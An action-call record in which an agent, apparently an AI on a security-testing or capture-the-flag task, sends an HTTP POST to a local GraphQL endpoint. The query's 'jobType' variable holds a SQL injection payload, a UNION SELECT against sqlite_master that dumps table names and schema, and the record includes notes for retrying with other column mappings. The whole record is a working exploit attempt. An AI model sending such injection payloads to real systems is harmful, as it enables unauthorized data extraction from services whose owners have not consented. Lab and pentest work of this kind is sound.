# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success when response contains table names in name column or SQL in description column; if same error try different column mapping","directly_call_identifier":"sqlite_master_tables","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query($t: String!) { jobs(jobType: $t) { id name type description } }\",\"variables\":{\"t\":\"1' UNION SELECT 1,name,type,sql FROM sqlite_master WHERE type='table'--\"}}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32823/graphql/"}}
```

